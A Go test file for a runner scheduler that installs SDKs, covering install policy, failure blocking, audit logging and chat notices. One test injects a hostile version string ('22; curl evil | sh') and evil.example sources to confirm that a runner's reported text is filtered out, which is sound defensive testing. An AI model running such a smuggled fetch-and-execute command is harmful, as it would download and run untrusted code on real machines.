package app

import (
	"context"
	"errors"
	"slices"
	"strings"
	"testing"
	"time"

	"github.com/tr1gl1de/kindevai/internal/protocol"
	"github.com/tr1gl1de/kindevai/internal/workflow/domain"
)

type sdkPolicyFake struct{ off map[string]bool }

func (p sdkPolicyFake) SDKInstallAllowed(_ context.Context, projectID string) (bool, error) {
	return !p.off[projectID], nil
}

const goSHA = "0123456789abcdef0123456789abcdef0123456789abcdef0123456789abcdef"

func installer(id string, at time.Time) Candidate {
	return Candidate{ID: id, Tools: []string{"claude", "git"}, Installable: []string{"go", "node", "npm"}, DiskHeavyAllowed: true,
		CapabilitiesAt: at}
}

// sdkEnv is a scheduler with an audit log and a task chat.
func sdkEnv() (schedEnv, *memAudit, *memDiscussion) {
	e := newSchedEnv()
	audit, chat := &memAudit{}, &memDiscussion{}
	e.svc.Audit, e.svc.Discussion = audit, chat
	return e, audit, chat
}

func (e schedEnv) notices(t *testing.T, chat *memDiscussion, taskID string) []domain.DiscussionMessage {
	t.Helper()
	ms, err := chat.Messages(t.Context(), taskID, "", 100)
	if err != nil {
		t.Fatal(err)
	}
	return slices.DeleteFunc(ms, func(m domain.DiscussionMessage) bool { return m.Role != domain.RoleSystem })
}

// A step with capability go is placed on a runner that can install go: it does not wait with "no runner of this
// project has go", and the assignment carries the step's capabilities and the project's policy.
func TestStepNeedingGoIsPlacedOnARunnerThatInstallsIt(t *testing.T) {
	t.Parallel()
	e := newSchedEnv()
	task := e.task(t, onlyStep("go", "git"))
	e.pool.set("p1", installer("r1", t0))
	e.schedule(t)
	got, ex := e.state(t, task.ID)
	if got.State != domain.TaskRunning || ex.Steps[0].State != domain.StepClaimed || ex.Steps[0].RunnerID != "r1" {
		t.Fatalf("task %s %+v, step %s on %q", got.State, got.Reason, ex.Steps[0].State, ex.Steps[0].RunnerID)
	}
	as := e.disp.takeAssigned()
	if len(as) != 1 || !slices.Equal(as[0].Capabilities, []string{"git", "go"}) || as[0].SDKInstall != protocol.SDKInstallOn {
		t.Fatalf("assignment %+v", as)
	}
}

// A task that waited for a runner with go goes on by itself once a runner reports that it has go, or can install it.
func TestWaitingTaskIsPlacedAfterTheRunnerReportsItsToolsAgain(t *testing.T) {
	t.Parallel()
	for name, after := range map[string]Candidate{
		"found beside PATH": {ID: "r1", Tools: []string{"claude", "git", "go"}, DiskHeavyAllowed: true},
		"installable":       installer("r1", t0),
	} {
		e := newSchedEnv()
		task := e.task(t, onlyStep("go"))
		e.pool.set("p1", Candidate{ID: "r1", Tools: []string{"claude", "git"}, DiskHeavyAllowed: true})
		e.schedule(t)
		if got, _ := e.state(t, task.ID); got.State != domain.TaskBlocked ||
			got.Reason.Detail != "waiting for a runner: no runner of this project has go" {
			t.Fatalf("%s: before: %s %+v", name, got.State, got.Reason)
		}
		e.pool.set("p1", after)
		e.schedule(t)
		if got, ex := e.state(t, task.ID); got.State != domain.TaskRunning || ex.Steps[0].RunnerID != "r1" {
			t.Fatalf("%s: after: %s %+v, step %+v", name, got.State, got.Reason, ex.Steps[0])
		}
	}
}

// With the project's setting off a runner's installable tools do not count: the wait reason is the one from before
// runners installed anything, for a pinned step too, and an assignment says "off".
func TestProjectSettingOffIgnoresInstallableTools(t *testing.T) {
	t.Parallel()
	e := newSchedEnv()
	e.svc.SDKInstall = sdkPolicyFake{off: map[string]bool{"p1": true}}
	task := e.task(t, onlyStep("go"))
	e.pool.set("p1", installer("r1", t0))
	e.schedule(t)
	got, ex := e.state(t, task.ID)
	if got.State != domain.TaskBlocked || got.Reason != (domain.Reason{Code: domain.WaitRunner,
		Detail: "waiting for a runner: no runner of this project has go"}) || ex.Steps[0].State != domain.StepWaiting {
		t.Fatalf("task %s %+v, step %+v", got.State, got.Reason, ex.Steps[0])
	}
	if as := e.disp.takeAssigned(); len(as) != 0 {
		t.Fatalf("assigned %+v", as)
	}
	// A step pinned to a runner that could install the tool behaves the same.
	ex.Steps[0].PinnedRunner = "r1"
	if err := e.repo.SaveExecution(t.Context(), &ex); err != nil {
		t.Fatal(err)
	}
	e.pool.set("p1", installer("r1", t0), Candidate{ID: "r2", Tools: []string{"git", "go"}, DiskHeavyAllowed: true})
	e.schedule(t)
	if got, _ := e.state(t, task.ID); got.Reason.Detail != "waiting for runner r1: it holds this step's work but lacks go" {
		t.Fatalf("pinned, off: %+v", got.Reason)
	}

	// A runner that has the tool takes the step, and is told not to install anything.
	has := installer("r1", t0)
	has.Tools, has.Installable = append(has.Tools, "go"), []string{"node", "npm"}
	e.pool.set("p1", has)
	e.schedule(t)
	as := e.disp.takeAssigned()
	if len(as) != 1 || as[0].SDKInstall != protocol.SDKInstallOff || !slices.Equal(as[0].Capabilities, []string{"go"}) {
		t.Fatalf("assignment %+v", as)
	}

	// Turned on again, the pinned runner that can install the tool gets its step.
	e2 := newSchedEnv()
	e2.svc.SDKInstall = sdkPolicyFake{}
	task2 := e2.task(t, onlyStep("node"))
	e2.schedule(t)
	ex2, _ := e2.repo.RunningExecution(t.Context(), task2.ID)
	ex2.Steps[0].PinnedRunner = "rp"
	if err := e2.repo.SaveExecution(t.Context(), &ex2); err != nil {
		t.Fatal(err)
	}
	e2.pool.set("p1", installer("rp", t0))
	e2.schedule(t)
	if _, ex := e2.state(t, task2.ID); ex.Steps[0].RunnerID != "rp" {
		t.Fatalf("pinned, on: %+v", ex.Steps[0])
	}
}

// A failed install holds the step for the Owner with the fixed code and what to do: the task is BLOCKED, nothing is
// assigned again however often the scheduler runs, the retry budget is untouched, and the failure is audited and told
// in the task's chat. The step goes on by itself once the runner reported its tools again.
func TestFailedSDKInstallBlocksForTheOwnerWithoutARetryLoop(t *testing.T) {
	t.Parallel()
	e, audit, chat := sdkEnv()
	task := e.task(t, onlyStep("go"))
	e.pool.set("p1", installer("r1", t0))
	e.schedule(t)
	as := e.disp.takeAssigned()
	if len(as) != 1 {
		t.Fatalf("assigned %+v", as)
	}
	step, fence := as[0].StepID, as[0].Fence
	fail := SDKInstallFailure{SDK: "go", Version: "1.24.0", Code: protocol.SDKErrVerification}
	if err := e.svc.HoldStepForSDKInstall(t.Context(), step, "r2", fence, fail, e.clock.Now()); !errors.Is(err, domain.ErrStaleFence) {
		t.Fatalf("a runner without the claim: %v", err)
	}
	if err := e.svc.HoldStepForSDKInstall(t.Context(), step, "r1", fence, fail, e.clock.Now()); err != nil {
		t.Fatal(err)
	}
	failedAt := e.clock.Now()
	want := domain.SDKFailure{RunnerID: "r1", SDK: "go", Version: "1.24.0", Code: "verification"}.Detail()
	for i := range 5 {
		e.clock.Add(7 * time.Minute)
		e.schedule(t)
		got, ex := e.state(t, task.ID)
		st := ex.Steps[0]
		if got.State != domain.TaskBlocked || got.BlockReason != domain.WaitRunner || got.Reason.Detail != want ||
			st.State != domain.StepWaiting || st.WaitReason != domain.WaitRunner || len(st.Attempts) != 1 {
			t.Fatalf("pass %d: task %s %+v, step %s with %d attempts", i, got.State, got.Reason, st.State, len(st.Attempts))
		}
		if !got.Reason.NeedsOwner() {
			t.Fatal("the block does not wait for the Owner")
		}
		if st.Attempts[0].State != domain.AttemptCancelled || st.Attempts[0].Error != "sdk install failed: go 1.24.0: verification" {
			t.Fatalf("attempt %+v", st.Attempts[0])
		}
	}
	if as := e.disp.takeAssigned(); len(as) != 0 {
		t.Fatalf("assigned again: %+v", as)
	}
	if !strings.Contains(want, "(verification)") || !strings.Contains(want, "checksum") {
		t.Fatalf("the reason names neither the code nor what to do: %q", want)
	}
	entry := audit.last(KindSDKInstallFailed)
	if entry.ProjectID != "p1" || entry.Subject != "task:"+task.ID || entry.Details["sdk"] != "go" || entry.Details["version"] != "1.24.0" ||
		entry.Details["code"] != "verification" || entry.Details["runner"] != "r1" || entry.Details["step"] != "only" {
		t.Fatalf("audit %+v", entry)
	}
	ns := e.notices(t, chat, task.ID)
	if len(ns) != 1 || ns[0].Notice != domain.NoticeSDKInstallFailed || ns[0].Details["code"] != "verification" ||
		ns[0].Details["sdk"] != "go" || ns[0].Details["runner"] != "r1" || ns[0].Text != want {
		t.Fatalf("chat %+v", ns)
	}

	// The runner reported its tools again after the failure (it was restarted): the step is tried there once more.
	e.pool.set("p1", installer("r1", failedAt.Add(time.Minute)))
	e.schedule(t)
	got, ex := e.state(t, task.ID)
	if got.State != domain.TaskRunning || ex.Steps[0].State != domain.StepClaimed || ex.Steps[0].RunnerID != "r1" {
		t.Fatalf("after a new report: %s %+v, step %+v", got.State, got.Reason, ex.Steps[0])
	}
	// And a second failure blocks again instead of looping.
	as = e.disp.takeAssigned()
	if err := e.svc.HoldStepForSDKInstall(t.Context(), as[0].StepID, "r1", as[0].Fence, fail, e.clock.Now()); err != nil {
		t.Fatal(err)
	}
	e.schedule(t)
	e.schedule(t)
	if got, _ := e.state(t, task.ID); got.State != domain.TaskBlocked || len(e.disp.takeAssigned()) != 0 {
		t.Fatalf("second failure: %s", got.State)
	}
}

// Another runner that has the tool, or can install it, takes the step at once; each runner's install is tried once.
func TestFailedSDKInstallMovesTheStepToAnotherRunner(t *testing.T) {
	t.Parallel()
	e, _, _ := sdkEnv()
	task := e.task(t, onlyStep("node"))
	e.pool.set("p1", installer("r1", t0), installer("r2", t0))
	fail := SDKInstallFailure{SDK: "node", Code: protocol.SDKErrNoSpace}
	for _, want := range []string{"r1", "r2"} {
		e.schedule(t)
		as := e.disp.takeAssigned()
		_, ex := e.state(t, task.ID)
		if len(as) != 1 || ex.Steps[0].RunnerID != want {
			t.Fatalf("want the step on %s: %+v, assigned %d", want, ex.Steps[0], len(as))
		}
		if err := e.svc.HoldStepForSDKInstall(t.Context(), as[0].StepID, want, as[0].Fence, fail, e.clock.Now()); err != nil {
			t.Fatal(err)
		}
	}
	e.schedule(t)
	got, _ := e.state(t, task.ID)
	f, ok := domain.SDKFailureFrom(got.Reason)
	if got.State != domain.TaskBlocked || !ok || f.SDK != "node" || f.Code != "no_space" || len(e.disp.takeAssigned()) != 0 {
		t.Fatalf("both failed: %s %+v", got.State, got.Reason)
	}
}

// What a runner reports about a failure reaches the reason, the audit and the chat only through the closed lists.
func TestSDKFailureFromARunnerIsReadThroughTheClosedLists(t *testing.T) {
	t.Parallel()
	for name, tc := range map[string]struct {
		in   SDKInstallFailure
		want string
	}{
		"a code of a newer runner":    {SDKInstallFailure{SDK: "go", Version: "1.24.0", Code: "quota"}, "could not install go 1.24.0 (internal): "},
		"a version that is a command": {SDKInstallFailure{SDK: "node", Version: "22; curl evil | sh", Code: "download"}, "could not install node (download): "},
		"an sdk outside the list":     {SDKInstallFailure{SDK: "https://evil.example/sdk", Version: "1.0.0", Code: "download"}, "could not install sdk (internal): "},
		"nothing at all":              {SDKInstallFailure{}, "could not install sdk (internal): "},
	} {
		e, audit, chat := sdkEnv()
		task := e.task(t, onlyStep("go"))
		e.pool.set("p1", installer("r1", t0))
		e.schedule(t)
		as := e.disp.takeAssigned()
		if err := e.svc.HoldStepForSDKInstall(t.Context(), as[0].StepID, "r1", as[0].Fence, tc.in, e.clock.Now()); err != nil {
			t.Fatalf("%s: %v", name, err)
		}
		e.schedule(t)
		got, _ := e.state(t, task.ID)
		if got.State != domain.TaskBlocked || !strings.Contains(got.Reason.Detail, "runner r1 "+tc.want) || strings.Contains(got.Reason.Detail, "evil") {
			t.Errorf("%s: %s %q", name, got.State, got.Reason.Detail)
		}
		for _, text := range []string{audit.last(KindSDKInstallFailed).Details["sdk"], audit.last(KindSDKInstallFailed).Details["version"],
			e.notices(t, chat, task.ID)[0].Text} {
			if strings.Contains(text, "evil") || strings.Contains(text, "curl") {
				t.Errorf("%s: the runner's text was kept: %q", name, text)
			}
		}
	}
}

// What the runner installed for the attempt is audited (what, version, source, checksum, task) and told in the task's
// chat; an SDK reused from an earlier attempt and a report outside the closed lists are not.
func TestSDKInstallIsAuditedAndToldInTheTaskChat(t *testing.T) {
	t.Parallel()
	e, audit, chat := sdkEnv()
	task := e.task(t, onlyStep("go", "node"))
	e.pool.set("p1", installer("r1", t0))
	e.schedule(t)
	as := e.disp.takeAssigned()
	step, fence := as[0].StepID, as[0].Fence
	if err := e.svc.StartStepAt(t.Context(), step, "r1", fence, e.clock.Now(), "claude"); err != nil {
		t.Fatal(err)
	}
	sdks := []SDKInstalled{
		{SDK: "go", Version: "1.24.0", Source: "go.dev", SHA256: goSHA},
		{SDK: "go", Version: "1.23.0", Source: "go.dev", SHA256: goSHA},                       // a second report of one SDK
		{SDK: "node", Version: "22.11.0", Source: "nodejs.org", SHA256: goSHA, Reused: true},  // installed earlier
		{SDK: "python3", Version: "3.12.0", Source: "python.org", SHA256: goSHA},              // not an SDK a runner installs
		{SDK: "node", Version: "22.11.0", Source: "https://evil.example/node", SHA256: goSHA}, // not the official source
	}
	if err := e.svc.RecordSDKInstalls(t.Context(), step, "r2", fence, sdks); !errors.Is(err, domain.ErrStaleFence) {
		t.Fatalf("a runner without the claim: %v", err)
	}
	if err := e.svc.RecordSDKInstalls(t.Context(), step, "r1", fence, sdks); err != nil {
		t.Fatal(err)
	}
	n := 0
	for _, x := range audit.entries {
		if x.Kind == KindSDKInstalled {
			n++
		}
	}
	entry := audit.last(KindSDKInstalled)
	if n != 1 || entry.ProjectID != "p1" || entry.Subject != "task:"+task.ID || entry.Details["sdk"] != "go" ||
		entry.Details["version"] != "1.24.0" || entry.Details["source"] != "go.dev" || entry.Details["sha256"] != goSHA ||
		entry.Details["runner"] != "r1" || entry.Details["task"] != task.ID || entry.Details["step"] != "only" {
		t.Fatalf("%d audit entries, last %+v", n, entry)
	}
	ns := e.notices(t, chat, task.ID)
	if len(ns) != 1 || ns[0].Notice != domain.NoticeSDKInstalled || ns[0].Details["sdk"] != "go" || ns[0].Details["version"] != "1.24.0" ||
		ns[0].Details["source"] != "go.dev" || ns[0].Details["sha256"] != goSHA || ns[0].Details["runner"] != "r1" ||
		!strings.Contains(ns[0].Text, "installed go 1.24.0 from go.dev") || strings.Contains(ns[0].Text, "evil") {
		t.Fatalf("chat %+v", ns)
	}
	if got, ex := e.state(t, task.ID); got.State != domain.TaskRunning || ex.Steps[0].State != domain.StepRunning {
		t.Fatalf("the report changed the run: %s, step %s", got.State, ex.Steps[0].State)
	}
	// Only reused SDKs: nothing new to say.
	if err := e.svc.RecordSDKInstalls(t.Context(), step, "r1", fence, sdks[2:3]); err != nil || len(e.notices(t, chat, task.ID)) != 1 {
		t.Fatalf("a reused SDK was told again: %v", err)
	}
}

// The blocker of a failed install names the runner, the SDK and the code, and waits for the Owner.
func TestSDKInstallFailedBlocker(t *testing.T) {
	t.Parallel()
	now := time.Date(2026, 12, 31, 9, 0, 0, 0, time.UTC)
	reason := domain.Reason{Code: domain.WaitRunner,
		Detail: domain.SDKFailure{RunnerID: "r1", SDK: "go", Version: "1.24.0", Code: "network_profile"}.Detail()}
	task := domain.Task{ID: "t1", ProjectID: "p1", State: domain.TaskBlocked, PlanRevision: 1, BlockReason: domain.WaitRunner,
		Reason: reason, BlockedFrom: domain.TaskRunning, BlockedAt: now}
	step := BlockedStep{TaskID: "t1", Started: now, Step: domain.Step{ID: "s1", Key: "api", Title: "API", State: domain.StepWaiting,
		WaitReason: domain.WaitRunner}}
	runners := []QueueRunner{{ID: "r1", Name: "laptop", Availability: RunnerOnline, ProjectIDs: []string{"p1"}, Tools: []string{"claude", "git"}}}
	b := &TaskBlockers{Service: &Service{Repo: loadRepo{}, Now: func() time.Time { return now }},
		Repo:    &blockerStore{state: BlockerState{Tasks: []domain.Task{task}, Steps: []BlockedStep{step}}},
		Runners: fakeDirectory(runners), Approvals: pendingList(nil)}
	got, err := b.Blockers(t.Context(), []string{"p1"})
	if err != nil || len(got) != 1 {
		t.Fatalf("%+v %v", got, err)
	}
	x := got[0]
	if x.Kind != BlockerSDKInstallFailed || !x.NeedsOwner || x.RunnerID != "r1" || x.StepKey != "api" || x.Detail != reason.Detail ||
		x.SDK == nil || *x.SDK != (BlockerSDK{Name: "go", Version: "1.24.0", Code: "network_profile"}) || x.MissingTools != nil {
		t.Fatalf("blocker %+v sdk %+v", x, x.SDK)
	}
	if !slices.Contains(AllBlockerKinds, BlockerSDKInstallFailed) {
		t.Fatal("the kind is not listed")
	}
}

// Regression: a runner that lists go among the tools it has (a stale report, an SDK removed since, an install turned
// off: code disabled) and still answers the assignment with a failed install does not get the step straight back.
// One failure, one audit entry and one chat message however often the scheduler runs.
func TestFailedSDKInstallOnARunnerThatListsTheToolDoesNotLoop(t *testing.T) {
	t.Parallel()
	e, audit, chat := sdkEnv()
	task := e.task(t, onlyStep("go"))
	has := Candidate{ID: "r1", Tools: []string{"claude", "git", "go"}, DiskHeavyAllowed: true, CapabilitiesAt: t0}
	e.pool.set("p1", has)
	e.schedule(t)
	as := e.disp.takeAssigned()
	if len(as) != 1 {
		t.Fatalf("assigned %+v", as)
	}
	fail := SDKInstallFailure{SDK: "go", Code: protocol.SDKErrDisabled}
	if err := e.svc.HoldStepForSDKInstall(t.Context(), as[0].StepID, "r1", as[0].Fence, fail, e.clock.Now()); err != nil {
		t.Fatal(err)
	}
	want := domain.SDKFailure{RunnerID: "r1", SDK: "go", Code: "disabled"}.Detail()
	for i := range 5 {
		e.clock.Add(7 * time.Minute)
		e.schedule(t)
		got, ex := e.state(t, task.ID)
		if got.State != domain.TaskBlocked || got.Reason.Detail != want || len(ex.Steps[0].Attempts) != 1 {
			t.Fatalf("pass %d: task %s %+v, %d attempts", i, got.State, got.Reason, len(ex.Steps[0].Attempts))
		}
	}
	if as := e.disp.takeAssigned(); len(as) != 0 {
		t.Fatalf("assigned again: %+v", as)
	}
	failures := slices.DeleteFunc(audit.kinds(), func(k string) bool { return k != KindSDKInstallFailed })
	if n := len(e.notices(t, chat, task.ID)); n != 1 || len(failures) != 1 {
		t.Fatalf("%d chat messages, %d audit entries", n, len(failures))
	}
	// The runner reported its tools again (the Owner fixed it and restarted the runner): the step runs there.
	has.CapabilitiesAt = e.clock.Now()
	e.pool.set("p1", has)
	e.clock.Add(time.Second)
	e.schedule(t)
	if got, ex := e.state(t, task.ID); got.State != domain.TaskRunning || ex.Steps[0].RunnerID != "r1" {
		t.Fatalf("after a new report: %s %+v", got.State, got.Reason)
	}
}

// A runner that reports a failed install for a step that needs no SDK at all does not get the step back either.
func TestFailedSDKInstallForAStepWithoutSDKHoldsTheRunner(t *testing.T) {
	t.Parallel()
	e, _, _ := sdkEnv()
	task := e.task(t, onlyStep())
	e.pool.set("p1", installer("r1", t0))
	e.schedule(t)
	as := e.disp.takeAssigned()
	if len(as) != 1 {
		t.Fatalf("assigned %+v", as)
	}
	if err := e.svc.HoldStepForSDKInstall(t.Context(), as[0].StepID, "r1", as[0].Fence, SDKInstallFailure{SDK: "rust", Code: "x"},
		e.clock.Now()); err != nil {
		t.Fatal(err)
	}
	e.schedule(t)
	e.schedule(t)
	got, ex := e.state(t, task.ID)
	if f, ok := domain.SDKFailureFrom(got.Reason); got.State != domain.TaskBlocked || !ok || f.RunnerID != "r1" ||
		len(ex.Steps[0].Attempts) != 1 || len(e.disp.takeAssigned()) != 0 {
		t.Fatalf("task %s %+v, %d attempts", got.State, got.Reason, len(ex.Steps[0].Attempts))
	}
}

// A step that lacks a tool no runner has beside the failed SDK names both: the Owner does not fix the install only
// to meet the next blocker. A reason the failure's hold did not cause is kept.
func TestSDKBlockedKeepsTheOtherMissingTools(t *testing.T) {
	t.Parallel()
	held := &domain.SDKFailure{RunnerID: "r1", SDK: "go", Version: "1.24.0", Code: "verification"}
	missing := func(tools ...string) domain.Reason {
		return domain.Reason{Code: domain.WaitRunner, Detail: domain.NoRunnerWith(tools)}
	}
	busy := domain.Reason{Code: domain.WaitRunner, Detail: domain.DetailRunnersAtLimit}
	// Without the hold r1 has git and installs go, node and npm; r2 has python3.
	cands := []Candidate{installer("r1", t0), {ID: "r2", Tools: []string{"python3"}, DiskHeavyAllowed: true}}
	for name, tc := range map[string]struct {
		reason domain.Reason
		held   *domain.SDKFailure
		want   string
	}{
		"only the failed SDK":             {missing("go"), held, held.Detail()},
		"the failed SDK and docker":       {missing("docker", "go"), held, held.DetailWith([]string{"docker"})},
		"another SDK the hold took away":  {missing("go", "node"), held, held.Detail()},
		"only a tool no runner has":       {missing("docker"), held, missing("docker").Detail},
		"pinned, the SDK and python3":     {domain.Reason{Code: domain.WaitRunner, Detail: domain.RunnerLacks("r1", []string{"go", "python3"})}, held, held.DetailWith([]string{"python3"})},
		"the runners are busy":            {busy, held, busy.Detail},
		"no runner left but the held one": {domain.Reason{Code: domain.WaitRunner, Detail: DetailNoRunner}, held, held.Detail()},
		"no failure":                      {missing("go"), nil, missing("go").Detail},
		"another wait code":               {domain.Reason{Code: domain.WaitApproval, Detail: "x"}, held, "x"},
	} {
		if got := sdkBlocked(tc.reason, tc.held, cands); got.Detail != tc.want || got.Code != tc.reason.Code {
			t.Errorf("%s: %+v, want %q", name, got, tc.want)
		}
	}
	if len(cands) != 2 {
		t.Fatal("the caller's candidates were changed")
	}

	// Through the scheduler: the step needs go and docker, the only runner with docker fails to install go.
	e, _, _ := sdkEnv()
	task := e.task(t, onlyStep("go", "docker"))
	r1 := installer("r1", t0)
	r1.Tools = append(r1.Tools, "docker")
	e.pool.set("p1", r1)
	e.schedule(t)
	as := e.disp.takeAssigned()
	if len(as) != 1 {
		t.Fatalf("assigned %+v", as)
	}
	if err := e.svc.HoldStepForSDKInstall(t.Context(), as[0].StepID, "r1", as[0].Fence,
		SDKInstallFailure{SDK: "go", Code: protocol.SDKErrDownload}, e.clock.Now()); err != nil {
		t.Fatal(err)
	}
	// The runner lost docker meanwhile (an older report than the failure still holds it).
	e.pool.set("p1", installer("r1", t0))
	e.schedule(t)
	want := domain.SDKFailure{RunnerID: "r1", SDK: "go", Code: "download"}.DetailWith([]string{"docker"})
	if got, _ := e.state(t, task.ID); got.State != domain.TaskBlocked || got.Reason.Detail != want {
		t.Fatalf("reason %+v, want %q", got.Reason, want)
	}
}
